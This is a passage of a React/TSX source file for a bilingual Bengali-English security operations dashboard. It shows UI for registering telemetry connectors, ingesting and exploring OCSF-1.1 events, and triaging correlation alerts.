              <span className="text-xl font-bold font-mono text-purple-700 dark:text-purple-300 tabular-nums">{activeIncidentsCount}</span>
              <span className="text-xs text-[var(--text-muted)]">/ {incidents.length} {bn ? 'মোট' : 'total'}</span>
            </div>
          </div>
        </div>
      </div>

      {/* Feedback Alerts */}
      {errorMsg && (
        <div role="alert" className="rounded-md border border-[var(--status-danger-border)] bg-[var(--status-danger-bg)] px-4 py-3 text-xs text-[var(--status-danger)] flex items-start gap-2">
          <XCircle className="h-4 w-4 shrink-0 mt-0.5" />
          <span>{errorMsg}</span>
        </div>
      )}
      {noticeMsg && (
        <div role="status" className="rounded-md border border-[var(--status-success-border)] bg-[var(--status-success-bg)] px-4 py-3 text-xs text-[var(--status-success)] flex items-start gap-2">
          <CheckCircle2 className="h-4 w-4 shrink-0 mt-0.5" />
          <span>{noticeMsg}</span>
        </div>
      )}

      {/* Sub-navigation Tabs */}
      <div className="flex flex-wrap gap-2 border-b border-[var(--border-subtle)] pb-3">
        {(
          [
            {
              id: 'connectors' as const,
              icon: Radio,
              labelBn: `১. টেলিমেট্রি কানেক্টর (${connectors.length})`,
              labelEn: `1. Connectors & Health (${connectors.length})`,
            },
            {
              id: 'events' as const,
              icon: Database,
              labelBn: `২. OCSF ইনজেশন ও এক্সপ্লোরার (${events.length})`,
              labelEn: `2. OCSF Ingestion & Explorer (${events.length})`,
            },
            {
              id: 'alerts' as const,
              icon: ShieldAlert,
              labelBn: `৩. লাইভ অ্যালার্ট ওয়ার্কবেঞ্চ (${alerts.length})`,
              labelEn: `3. Live Alerts Workbench (${alerts.length})`,
            },
            {
              id: 'incidents' as const,
              icon: Flame,
              labelBn: `৪. ইনসিডেন্ট লাইফসাইকেল (${incidents.length})`,
              labelEn: `4. Incident Lifecycle (${incidents.length})`,
            },
            {
              id: 'mitre' as const,
              icon: Target,
              labelBn: `৫. MITRE ATT&CK ও WORM অডিট`,
              labelEn: `5. MITRE ATT&CK & WORM Audit`,
            },
          ] as const
        ).map((tab) => {
          const Icon = tab.icon;
          const active = subTab === tab.id;
          return (
            <button
              key={tab.id}
              type="button"
              onClick={() => setSubTab(tab.id)}
              className={`inline-flex items-center gap-2 rounded-md px-3.5 py-2 text-xs font-semibold transition-colors cursor-pointer ${
                active
                  ? 'bg-[var(--accent-subtle)] text-[var(--accent-primary)] border border-[var(--accent-primary)]/40'
                  : 'bg-[var(--surface)] text-[var(--text-secondary)] border border-[var(--border-subtle)] hover:text-[var(--text-primary)]'
              }`}
            >
              <Icon className="h-3.5 w-3.5" />
              <span>{bn ? tab.labelBn : tab.labelEn}</span>
            </button>
          );
        })}
      </div>

      {/* ===================================================================== */}
      {/* TAB 1: CONNECTORS & HEALTH                                            */}
      {/* ===================================================================== */}
      {subTab === 'connectors' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-[var(--text-primary)]">
                {bn ? 'নিবন্ধিত ১৩-ধরনের টেলিমেট্রি কানেক্টর' : 'Registered Ingestion Connectors (13 Approved Types)'}
              </h3>
              <p className="text-xs text-[var(--text-secondary)]">
                {bn
                  ? 'প্রতিটি ইভেন্ট কেবল নিবন্ধিত ও সক্রিয় কানেক্টরের মাধ্যমে গৃহীত হয়। OT/SCADA ট্যাপ সর্বদা প্যাসিভ মোডে বাধ্যতামূলক।'
                  : 'Events are cryptographically bound to registered ACTIVE connectors. OT/SCADA taps enforce passive-only operation in both API and database rules.'}
              </p>
            </div>
            <button
              type="button"
              onClick={() => setShowConnForm((p) => !p)}
              className="inline-flex items-center gap-1.5 rounded-md bg-[var(--accent-primary)] px-3.5 py-2 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer shrink-0"
            >
              <Plus className="h-3.5 w-3.5" />
              {bn ? 'নতুন কানেক্টর নিবন্ধন' : 'Register Connector'}
            </button>
          </div>

          {showConnForm && (
            <form
              onSubmit={(e) => void handleRegisterConnector(e)}
              className="rounded-lg border border-[var(--accent-primary)]/40 bg-[var(--surface)] p-4 grid grid-cols-1 md:grid-cols-3 gap-3"
            >
              <div className="md:col-span-2">
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'কানেক্টরের নাম' : 'Connector Name'}
                </label>
                <input
                  type="text"
                  required
                  minLength={3}
                  maxLength={120}
                  value={connName}
                  onChange={(e) => setConnName(e.target.value)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)]"
                />
              </div>

              <div>
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'কানেক্টরের ধরন (১৩টি অনুমোদিত)' : 'Connector Type (13 Approved)'}
                </label>
                <select
                  value={connType}
                  onChange={(e) => handleConnectorTypeChange(e.target.value as ConnectorType)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)]"
                >
                  {CONNECTOR_TYPE_VALUES.map((ct) => (
                    <option key={ct} value={ct}>
                      {bn ? CONNECTOR_TYPE_LABELS[ct].bn : CONNECTOR_TYPE_LABELS[ct].en}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'অথেনটিকেশন মোড' : 'Authentication Mode'}
                </label>
                <select
                  value={connAuthMode}
                  onChange={(e) => setConnAuthMode(e.target.value as ConnectorAuthMode)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                >
                  {CONNECTOR_AUTH_MODE_VALUES.map((m) => (
                    <option key={m} value={m}>
                      {m}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'রিট্রাই নীতি' : 'Retry Policy'}
                </label>
                <select
                  value={connRetry}
                  onChange={(e) => setConnRetry(e.target.value as ConnectorRetryPolicy)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                >
                  {CONNECTOR_RETRY_POLICY_VALUES.map((r) => (
                    <option key={r} value={r}>
                      {r}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'রেট লিমিট (ইভেন্ট/মিনিট)' : 'Rate Limit (events/min)'}
                </label>
                <input
                  type="number"
                  min={1}
                  max={100000}
                  value={connRateLimit}
                  onChange={(e) => setConnRateLimit(Number(e.target.value))}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                />
              </div>

              <div>
                <label className="block text-[11px] font-mono text-[var(--text-muted)] mb-1">
                  {bn ? 'প্রভেন্যান্স' : 'Provenance'}
                </label>
                <select
                  value={connProvenance}
                  onChange={(e) => setConnProvenance(e.target.value as SiemProvenance)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                >
                  {SIEM_PROVENANCE_VALUES.map((p) => (
                    <option key={p} value={p}>
                      {p}
                    </option>
                  ))}
                </select>
              </div>

              <div className="md:col-span-2 flex items-center gap-3 pt-4">
                <label className="inline-flex items-center gap-2 text-xs text-[var(--text-primary)] cursor-pointer">
                  <input
                    type="checkbox"
                    checked={connType === 'ot_passive_tap' ? true : connOtPassive}
                    disabled={connType === 'ot_passive_tap'}
                    onChange={(e) => setConnOtPassive(e.target.checked)}
                    className="rounded border-[var(--border-strong)]"
                  />
                  <span>
                    {bn
                      ? 'OT/SCADA প্যাসিভ-অনলি গার্ডরেইল বাধ্যতামূলক (কোনো সক্রিয় কন্ট্রোল কমান্ড নয়)'
                      : 'Enforce OT/SCADA passive-only guardrail (zero active control actions)'}
                  </span>
                </label>
                {connType === 'ot_passive_tap' && (
                  <span className="rounded bg-[var(--status-warning-bg)] border border-[var(--status-warning-border)] px-2 py-0.5 text-[10px] font-mono text-[var(--status-warning)]">
                    LOCKED ON
                  </span>
                )}
              </div>

              <div className="md:col-span-3 flex items-center justify-end gap-2 pt-2 border-t border-[var(--border-subtle)]">
                <button
                  type="button"
                  onClick={() => setShowConnForm(false)}
                  className="rounded border border-[var(--border-strong)] px-3 py-1.5 text-xs text-[var(--text-secondary)] hover:bg-[var(--surface-secondary)] cursor-pointer"
                >
                  {bn ? 'বাতিল' : 'Cancel'}
                </button>
                <button
                  type="submit"
                  disabled={busy}
                  className="rounded bg-[var(--accent-primary)] px-4 py-1.5 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer disabled:opacity-50"
                >
                  {bn ? 'কানেক্টর সংরক্ষণ করুন' : 'Save Connector'}
                </button>
              </div>
            </form>
          )}

          {connectors.length === 0 ? (
            <div className="rounded-lg border border-dashed border-[var(--border-strong)] bg-[var(--surface-secondary)]/60 p-8 text-center space-y-2">
              <Inbox className="h-8 w-8 text-[var(--text-muted)] mx-auto" />
              <div className="text-sm font-semibold text-[var(--text-primary)]">
                {bn ? 'কোনো টেলিমেট্রি কানেক্টর নিবন্ধিত নেই' : 'No Telemetry Connectors Registered Yet'}
              </div>
              <p className="text-xs text-[var(--text-secondary)] max-w-md mx-auto">
                {bn
                  ? 'OCSF-1.1 ইভেন্ট ইনজেশন ও কোরিলেশন শুরু করতে উপরের "নতুন কানেক্টর নিবন্ধন" বাটনে ক্লিক করুন।'
                  : 'Register your first ingestion connector above to activate OCSF-1.1 event ingestion, quarantine DLQ, and baseline alert correlation.'}
              </p>
            </div>
          ) : (
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-3">
              {connectors.map((conn) => {
                const gap = isIngestionGap(conn);
                return (
                  <div
                    key={conn.id}
                    className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-3"
                  >
                    <div className="flex items-start justify-between gap-2">
                      <div>
                        <div className="flex items-center gap-2 flex-wrap">
                          <span className="text-sm font-bold text-[var(--text-primary)]">{conn.name}</span>
                          <span
                            className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${
                              conn.status === 'ACTIVE'
                                ? 'bg-[var(--status-success-bg)] text-[var(--status-success)] border-[var(--status-success-border)]'
                                : conn.status === 'PAUSED'
                                  ? 'bg-[var(--status-warning-bg)] text-[var(--status-warning)] border-[var(--status-warning-border)]'
                                  : 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]'
                            }`}
                          >
                            {conn.status}
                          </span>
                          {conn.otPassiveEnforced && (
                            <span className="rounded bg-[var(--accent-subtle)] border border-[var(--status-info-border)] px-1.5 py-0.5 text-[10px] font-mono text-[var(--accent-primary)]">
                              OT PASSIVE
                            </span>
                          )}
                        </div>
                        <div className="mt-1 text-[11px] text-[var(--text-secondary)] font-mono">
                          {bn ? CONNECTOR_TYPE_LABELS[conn.connectorType].bn : CONNECTOR_TYPE_LABELS[conn.connectorType].en} · {conn.authMode} · {conn.retryPolicy}
                        </div>
                      </div>
                      <span className="text-[10px] font-mono text-[var(--text-muted)]">{conn.provenance}</span>
                    </div>

                    <div className="grid grid-cols-3 gap-2 text-xs font-mono">
                      <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                        <div className="text-[10px] text-[var(--text-muted)]">ACCEPTED</div>
                        <div className="text-[var(--status-success)] font-bold tabular-nums">{conn.ingestedEventCount}</div>
                      </div>
                      <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                        <div className="text-[10px] text-[var(--text-muted)]">QUARANTINED</div>
                        <div className="text-[var(--status-warning)] font-bold tabular-nums">{conn.quarantinedEventCount}</div>
                      </div>
                      <div className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2.5 py-1.5">
                        <div className="text-[10px] text-[var(--text-muted)]">RATE CAP</div>
                        <div className="text-[var(--text-primary)] font-bold tabular-nums">{conn.rateLimitPerMin}/m</div>
                      </div>
                    </div>

                    <div className="flex items-center justify-between gap-2 text-[11px] pt-2 border-t border-[var(--border-subtle)]">
                      <div className="flex items-center gap-1.5 font-mono">
                        <Clock className="h-3.5 w-3.5 text-[var(--text-muted)]" />
                        {conn.lastIngestedAtMs > 0 ? (
                          <span className={gap ? 'text-[var(--status-warning)]' : 'text-[var(--text-secondary)]'}>
                            {new Date(conn.lastIngestedAtMs).toLocaleString()}
                          </span>
                        ) : (
                          <span className="text-[var(--status-warning)]">
                            {bn ? 'ইনজেশন গ্যাপ: এখনো কোনো ইভেন্ট আসেনি' : 'INGESTION GAP: Awaiting first telemetry'}
                          </span>
                        )}
                      </div>

                      {conn.status !== 'REVOKED' && (
                        <div className="flex items-center gap-1.5">
                          {conn.status === 'ACTIVE' ? (
                            <button
                              type="button"
                              disabled={busy}
                              onClick={() => void handleConnectorStatusChange(conn, 'PAUSED')}
                              className="inline-flex items-center gap-1 rounded border border-[var(--status-warning-border)] bg-[var(--status-warning-bg)] px-2 py-1 text-[10px] font-mono text-[var(--status-warning)] hover:opacity-90 cursor-pointer"
                            >
                              <PauseCircle className="h-3 w-3" />
                              Pause
                            </button>
                          ) : (
                            <button
                              type="button"
                              disabled={busy}
                              onClick={() => void handleConnectorStatusChange(conn, 'ACTIVE')}
                              className="inline-flex items-center gap-1 rounded border border-[var(--status-success-border)] bg-[var(--status-success-bg)] px-2 py-1 text-[10px] font-mono text-[var(--status-success)] hover:opacity-90 cursor-pointer"
                            >
                              <PlayCircle className="h-3 w-3" />
                              Resume
                            </button>
                          )}
                          <button
                            type="button"
                            disabled={busy}
                            onClick={() => void handleConnectorStatusChange(conn, 'REVOKED')}
                            className="inline-flex items-center gap-1 rounded border border-[var(--status-danger-border)] bg-[var(--status-danger-bg)] px-2 py-1 text-[10px] font-mono text-[var(--status-danger)] hover:opacity-90 cursor-pointer"
                          >
                            <Lock className="h-3 w-3" />
                            Revoke
                          </button>
                        </div>
                      )}
                    </div>
                  </div>
                );
              })}
            </div>
          )}

          {/* Baseline 6 Correlation Rules Reference */}
          <div className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-3">
            <div className="flex items-center justify-between">
              <h4 className="text-xs font-mono font-bold uppercase tracking-wider text-[var(--accent-primary)]">
                {bn ? 'সক্রিয় ৬টি বেসলাইন কোরিলেশন রুল (OCSF-1.1)' : 'Active Deterministic Correlation Rules (6 Baseline Rules)'}
              </h4>
              <span className="text-[10px] font-mono text-[var(--text-muted)]">Phase 3 Core Engine</span>
            </div>
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-2.5">
              {BASELINE_CORRELATION_RULES.map((rule) => (
                <div key={rule.ruleId} className="rounded border border-[var(--border-subtle)] bg-[var(--surface-secondary)] p-3 space-y-1">
                  <div className="flex items-center justify-between gap-2">
                    <span className="text-[11px] font-mono font-bold text-[var(--accent-primary)]">{rule.ruleId}</span>
                    <span className={`rounded border px-1.5 py-0.5 text-[9px] font-mono ${SEVERITY_BADGE[rule.severity]}`}>
                      {rule.severity}
                    </span>
                  </div>
                  <div className="text-xs font-semibold text-[var(--text-primary)]">
                    {bn ? rule.titleBn : rule.titleEn}
                  </div>
                  <div className="text-[10px] font-mono text-[var(--text-secondary)]">
                    {rule.mitreTechnique} · {rule.category} · threshold={rule.thresholdCount}
                  </div>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 2: OCSF-1.1 INGESTION PIPELINE & EVENT EXPLORER                   */}
      {/* ===================================================================== */}
      {subTab === 'events' && (
        <div className="space-y-5">
          {/* Ingestion Submission Card */}
          <form
            onSubmit={(e) => void handleIngestBatch(e)}
            className="rounded-lg border border-[var(--border-strong)] bg-[var(--surface)] p-4 space-y-4"
          >
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-3">
              <div>
                <h3 className="text-sm font-bold text-[var(--text-primary)]">
                  {bn ? 'OCSF-1.1 টেলিমেট্রি ব্যাচ ইনজেশন পাইপলাইন' : 'OCSF-1.1 Telemetry Batch Ingestion Pipeline'}
                </h3>
                <p className="text-xs text-[var(--text-secondary)]">
                  Telemetry Ingest → Quarantine DLQ → OCSF-1.1 Normalization → SHA-256 Dedup → Correlation Alerts
                </p>
              </div>
              <div className="flex flex-wrap gap-2">
                <button
                  type="button"
                  onClick={() => {
                    setIngestProvenance('SIMULATED');
                    setRawJsonPayload(buildSampleCorrelationBurst());
                  }}
                  className="rounded border border-[var(--status-warning-border)] bg-[var(--status-warning-bg)] px-2.5 py-1.5 text-[11px] font-mono font-semibold text-[var(--status-warning)] hover:opacity-90 cursor-pointer"
                >
                  {bn ? '৫-ইভেন্ট কোরিলেশন টেস্ট লোড' : 'Load 5-Event Correlation Test Burst (SIMULATED)'}
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setIngestProvenance('SIMULATED');
                    setRawJsonPayload(buildSampleOtPassiveBurst());
                  }}
                  className="rounded border border-[var(--accent-primary)]/40 bg-[var(--accent-subtle)] px-2.5 py-1.5 text-[11px] font-mono font-semibold text-[var(--accent-primary)] hover:opacity-90 cursor-pointer"
                >
                  {bn ? 'OT প্যাসিভ ট্যাপ টেস্ট' : 'Load OT Passive Burst (SIMULATED)'}
                </button>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <div className="md:col-span-2">
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                  {bn ? 'সক্রিয় কানেক্টর নির্বাচন করুন' : 'Select Active Connector'}
                </label>
                <select
                  value={selectedConnectorId}
                  onChange={(e) => setSelectedConnectorId(e.target.value)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                >
                  <option value="">
                    {connectors.filter((c) => c.status === 'ACTIVE').length === 0
                      ? bn
                        ? '-- প্রথমে ট্যাব ১ থেকে একটি ACTIVE কানেক্টর নিবন্ধন করুন --'
                        : '-- Register an ACTIVE connector in Tab 1 first --'
                      : bn
                        ? '-- কানেক্টর নির্বাচন করুন --'
                        : '-- Choose active connector --'}
                  </option>
                  {connectors
                    .filter((c) => c.status === 'ACTIVE')
                    .map((c) => (
                      <option key={c.id} value={c.id}>
                        {c.name} [{c.connectorType}{c.otPassiveEnforced ? ' · OT PASSIVE' : ''}]
                      </option>
                    ))}
                </select>
              </div>
              <div>
                <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                  {bn ? 'টেলিমেট্রি প্রভেন্যান্স ট্যাগ' : 'Telemetry Provenance Tag'}
                </label>
                <select
                  value={ingestProvenance}
                  onChange={(e) => setIngestProvenance(e.target.value as SiemProvenance)}
                  className="w-full rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-2 text-xs text-[var(--text-primary)] font-mono"
                >
                  {SIEM_PROVENANCE_VALUES.map((p) => (
                    <option key={p} value={p}>
                      {p}
                    </option>
                  ))}
                </select>
              </div>
            </div>

            <div>
              <label className="block text-[11px] font-mono text-[var(--text-secondary)] mb-1">
                {bn ? 'JSON টেলিমেট্রি ব্যাচ (১–৫০টি ইভেন্ট)' : 'JSON Telemetry Batch (1–50 events)'}
              </label>
              <textarea
                rows={8}
                value={rawJsonPayload}
                onChange={(e) => setRawJsonPayload(e.target.value)}
                className="w-full rounded border border-[var(--border-strong)] bg-[var(--code-bg)] p-3 text-xs font-mono text-[var(--code-text)] focus:border-[var(--accent-primary)] focus:outline-none"
              />
            </div>

            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
              <span className="text-[11px] text-[var(--text-secondary)]">
                {bn
                  ? 'ত্রুটিপূর্ণ ইভেন্ট কখনো নীরবে মুছে ফেলা হয় না — কোয়ারেন্টাইন DLQ-তে সংরক্ষিত থাকে।'
                  : 'Malformed records are never silently dropped — they are routed to Quarantine DLQ with SHA-256 digest.'}
              </span>
              <button
                type="submit"
                disabled={busy || !selectedConnectorId}
                className="inline-flex items-center gap-2 rounded-md bg-[var(--accent-primary)] px-4 py-2 text-xs font-semibold text-[var(--accent-primary-fg)] hover:bg-[var(--accent-primary-hover)] cursor-pointer disabled:opacity-50"
              >
                <Send className="h-3.5 w-3.5" />
                {bn ? 'পাইপলাইনে ইনজেস্ট করুন' : 'Run Ingestion Pipeline'}
              </button>
            </div>
          </form>

          {/* Last Pipeline Run Breakdown */}
          {lastIngestResult && (
            <div className="rounded-lg border border-[var(--status-success-border)] bg-[var(--surface)] p-4 space-y-3">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="text-xs font-mono font-bold text-[var(--status-success)]">
                  LAST PIPELINE EXECUTION · {lastIngestResult.pipeline.correlationId}
                </div>
                <div className="text-[11px] font-mono text-[var(--text-secondary)]">
                  Accepted: {lastIngestResult.persistedAccepted} · Quarantined: {lastIngestResult.persistedQuarantined} · Replay Skipped: {lastIngestResult.skippedExistingDuplicates} · New Alerts: {lastIngestResult.persistedAlerts}
                </div>
              </div>
              <div className="grid grid-cols-1 md:grid-cols-5 gap-2">
                {lastIngestResult.pipeline.pipelineStages.map((st) => (
                  <div
                    key={st.stage}
                    className={`rounded border p-2.5 text-[11px] space-y-1 ${
                      st.status === 'WARNING'
                        ? 'border-[var(--status-warning-border)] bg-[var(--status-warning-bg)]'
                        : 'border-[var(--border-subtle)] bg-[var(--surface-secondary)]'
                    }`}
                  >
                    <div className="font-mono font-bold text-[var(--text-primary)] text-[10px]">{st.stage}</div>
                    <div className="text-[var(--text-secondary)] leading-snug">{st.detail}</div>
                  </div>
                ))}
              </div>
            </div>
          )}

          {/* Event Explorer */}
          <div className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-4 space-y-4">
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-3">
              <h3 className="text-sm font-bold text-[var(--text-primary)]">
                {bn ? 'অপরিবর্তনীয় OCSF-1.1 ইভেন্ট এক্সপ্লোরার (Append-Only)' : 'Immutable OCSF-1.1 Event Explorer (Append-Only)'}
              </h3>
              <div className="flex flex-wrap items-center gap-2">
                <div className="relative">
                  <Search className="h-3.5 w-3.5 text-[var(--text-muted)] absolute left-2.5 top-2.5" />
                  <input
                    type="text"
                    value={eventSearch}
                    onChange={(e) => setEventSearch(e.target.value)}
                    placeholder={bn ? 'হোস্ট, অ্যাকশন, MITRE খুঁজুন...' : 'Search host, action, MITRE...'}
                    className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] pl-8 pr-3 py-1.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-muted)]"
                  />
                </div>
                <select
                  value={eventCategoryFilter}
                  onChange={(e) => setEventCategoryFilter(e.target.value)}
                  className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-1.5 text-xs text-[var(--text-primary)] font-mono"
                >
                  <option value="ALL">ALL CATEGORIES</option>
                  {OCSF_CATEGORY_VALUES.map((c) => (
                    <option key={c} value={c}>
                      {c}
                    </option>
                  ))}
                </select>
                <select
                  value={eventQuarantineFilter}
                  onChange={(e) => setEventQuarantineFilter(e.target.value as 'ALL' | 'ACCEPTED' | 'QUARANTINED')}
                  className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-1.5 text-xs text-[var(--text-primary)] font-mono"
                >
                  <option value="ALL">ACCEPTED + QUARANTINED</option>
                  <option value="ACCEPTED">ACCEPTED ONLY</option>
                  <option value="QUARANTINED">QUARANTINED DLQ ONLY</option>
                </select>
              </div>
            </div>

            {filteredEvents.length === 0 ? (
              <div className="py-8 text-center text-xs text-[var(--text-muted)]">
                {bn ? 'ফিল্টারের সাথে মিলে এমন কোনো ইভেন্ট পাওয়া যায়নি।' : 'No persisted OCSF-1.1 events match the current filter.'}
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-left text-xs">
                  <thead className="border-b border-[var(--border-subtle)] text-[10px] font-mono uppercase text-[var(--text-secondary)]">
                    <tr>
                      <th scope="col" className="py-2 pr-3">Status / Sev</th>
                      <th scope="col" className="py-2 pr-3">Category / Action</th>
                      <th scope="col" className="py-2 pr-3">Target / Actor</th>
                      <th scope="col" className="py-2 pr-3">Summary & MITRE</th>
                      <th scope="col" className="py-2">Idempotency / Provenance</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-[var(--border-subtle)]">
                    {filteredEvents.map((ev) => (
                      <tr key={ev.id} className="hover:bg-[var(--surface-secondary)] align-top">
                        <td className="py-2.5 pr-3 whitespace-nowrap space-y-1">
                          <div>
                            <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono ${SEVERITY_BADGE[ev.severity]}`}>
                              {ev.severity}
                            </span>
                          </div>
                          {ev.quarantineStatus === 'QUARANTINED' && (
                            <div>
                              <span className="rounded bg-[var(--status-warning-bg)] border border-[var(--status-warning-border)] px-1.5 py-0.5 text-[9px] font-mono text-[var(--status-warning)]">
                                QUARANTINED DLQ
                              </span>
                            </div>
                          )}
                        </td>
                        <td className="py-2.5 pr-3 font-mono">
                          <div className="text-[var(--accent-primary)] text-[11px]">{ev.category}</div>
                          <div className="text-[var(--text-primary)]">{ev.action}</div>
                          <div className="text-[10px] text-[var(--text-muted)]">{ev.outcome}</div>
                        </td>
                        <td className="py-2.5 pr-3 font-mono">
                          <div className="text-[var(--text-primary)]">{ev.targetAsset}</div>
                          <div className="text-[10px] text-[var(--text-secondary)]">
                            {ev.actorLabel} @ {ev.sourceHost}
                            {ev.sourceIp ? ` (${ev.sourceIp})` : ''}
                          </div>
                        </td>
                        <td className="py-2.5 pr-3 max-w-md">
                          <div className="text-[var(--text-primary)]">{ev.summary}</div>
                          {ev.quarantineReason && (
                            <div className="mt-1 text-[11px] text-[var(--status-warning)] font-mono">
                              DLQ Reason: {ev.quarantineReason}
                            </div>
                          )}
                          {ev.mitreTechniques.length > 0 && (
                            <div className="mt-1 flex flex-wrap gap-1">
                              {ev.mitreTechniques.map((m) => (
                                <span
                                  key={m}
                                  className="rounded bg-[var(--status-danger-bg)] border border-[var(--status-danger-border)] px-1.5 py-0.5 text-[10px] font-mono text-[var(--status-danger)]"
                                >
                                  {m}
                                </span>
                              ))}
                            </div>
                          )}
                        </td>
                        <td className="py-2.5 font-mono text-[10px] text-[var(--text-secondary)] whitespace-nowrap">
                          <div>key:{ev.idempotencyKey.slice(0, 12)}…</div>
                          <div>sha:{ev.rawDigestSha256.slice(0, 12)}…</div>
                          <div className="text-[var(--text-muted)]">{ev.provenance}</div>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 3: LIVE ALERTS WORKBENCH                                          */}
      {/* ===================================================================== */}
      {subTab === 'alerts' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-[var(--text-primary)]">
                {bn ? 'লাইভ অ্যালার্ট ট্রায়াজ ও ইনসিডেন্ট প্রমোশন ওয়ার্কবেঞ্চ' : 'Live Alerts Triage & Incident Promotion Workbench'}
              </h3>
              <p className="text-xs text-[var(--text-secondary)]">
                OPEN → TRIAGED → IN_PROGRESS → ESCALATED → RESOLVED / FALSE_POSITIVE / SUPPRESSED
              </p>
            </div>
            <div className="flex flex-wrap items-center gap-2">
              <button
                type="button"
                disabled={busy}
                onClick={() => void handleRunCrossBatchCorrelation()}
                className="inline-flex items-center gap-1.5 rounded border border-[var(--accent-primary)]/40 bg-[var(--accent-subtle)] px-3 py-1.5 text-xs font-semibold text-[var(--accent-primary)] hover:opacity-90 cursor-pointer disabled:opacity-50"
              >
                <Activity className="h-3.5 w-3.5" />
                {bn ? 'কোরিলেশন চালান (২৪ঘ)' : 'Run Correlation (24h)'}
              </button>
              <Filter className="h-3.5 w-3.5 text-[var(--text-muted)]" />
              <select
                value={alertStatusFilter}
                onChange={(e) => setAlertStatusFilter(e.target.value)}
                className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-1.5 text-xs text-[var(--text-primary)] font-mono"
              >
                <option value="ALL">ALL STATUSES</option>
                {ALERT_STATUS_VALUES.map((s) => (
                  <option key={s} value={s}>
                    {s}
                  </option>
                ))}
              </select>
              <select
                value={alertSeverityFilter}
                onChange={(e) => setAlertSeverityFilter(e.target.value)}
                className="rounded border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-2.5 py-1.5 text-xs text-[var(--text-primary)] font-mono"
              >
                <option value="ALL">ALL SEVERITIES</option>
                {SIEM_SEVERITY_VALUES.map((s) => (
                  <option key={s} value={s}>
                    {s}
                  </option>
                ))}
              </select>
            </div>
          </div>

          <ModalDialog
            open={Boolean(selectedAlert)}
            onClose={() => setSelectedAlert(null)}
            title={
              selectedAlert
                ? bn
                  ? selectedAlert.titleBn
                  : selectedAlert.titleEn
                : ''
            }
            subtitle={
              selectedAlert
                ? `${selectedAlert.ruleId} v${selectedAlert.ruleVersion} · ${selectedAlert.mitreTechnique} · Confidence ${selectedAlert.confidence}%`
                : undefined
            }
            closeLabel={bn ? 'বন্ধ করুন' : 'Close'}
            maxWidthClass="max-w-3xl"
          >
            {selectedAlert && (
              <div className="space-y-4">
                <div className="rounded border border-[var(--border-subtle)] bg-[var(--surface-secondary)] px-3 py-2 text-[11px] font-mono text-[var(--text-secondary)]">
                  Target: {selectedAlert.targetAsset} · Triggering Events: {selectedAlert.eventIds.join(', ')}
                </div>

                <div className="grid grid-cols-1 md:grid-cols-2 gap-4 pt-2 border-t border-[var(--border-subtle)]">
